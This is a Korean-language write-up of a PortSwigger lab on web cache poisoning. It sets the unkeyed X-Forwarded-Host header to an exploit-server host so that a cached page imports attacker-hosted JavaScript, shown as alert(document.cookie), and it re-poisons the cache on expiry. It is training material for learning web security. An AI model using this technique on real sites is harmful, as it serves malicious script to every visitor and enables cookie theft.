# 캐시 키에 없는 헤더를 이용한 웹 캐시 포이즈닝

- 원문: [Lab](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-an-unkeyed-header)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

캐시 키에 없는 헤더로 스크립트 출처를 오염.

## 풀이

`X-Forwarded-Host`(unkeyed)가 `tracking.js` import의 절대 URL 생성에 쓰인다.

1. 홈 `GET /`를 Repeater로, cache-buster(`?cb=1234`) 추가.
2. `X-Forwarded-Host: example.com`을 넣으면 `/resources/js/tracking.js`를 불러오는 URL이 그 값으로 생성됨을 확인. 재전송 시 `X-Cache: hit`.
3. 익스플로잇 서버에 `/resources/js/tracking.js` 파일로 `alert(document.cookie)` 저장.
4. cache-buster를 빼고 다음 헤더로 반영 + hit까지 반복:

```
X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
```

5. 캐시 만료(30초)가 있으니 피해자가 열 때까지 몇 초마다 재오염.

## 포인트

- unkeyed `X-Forwarded-Host`가 스크립트 import 호스트를 바꾸면, 캐시 오염으로 모든 방문자에게 XSS.
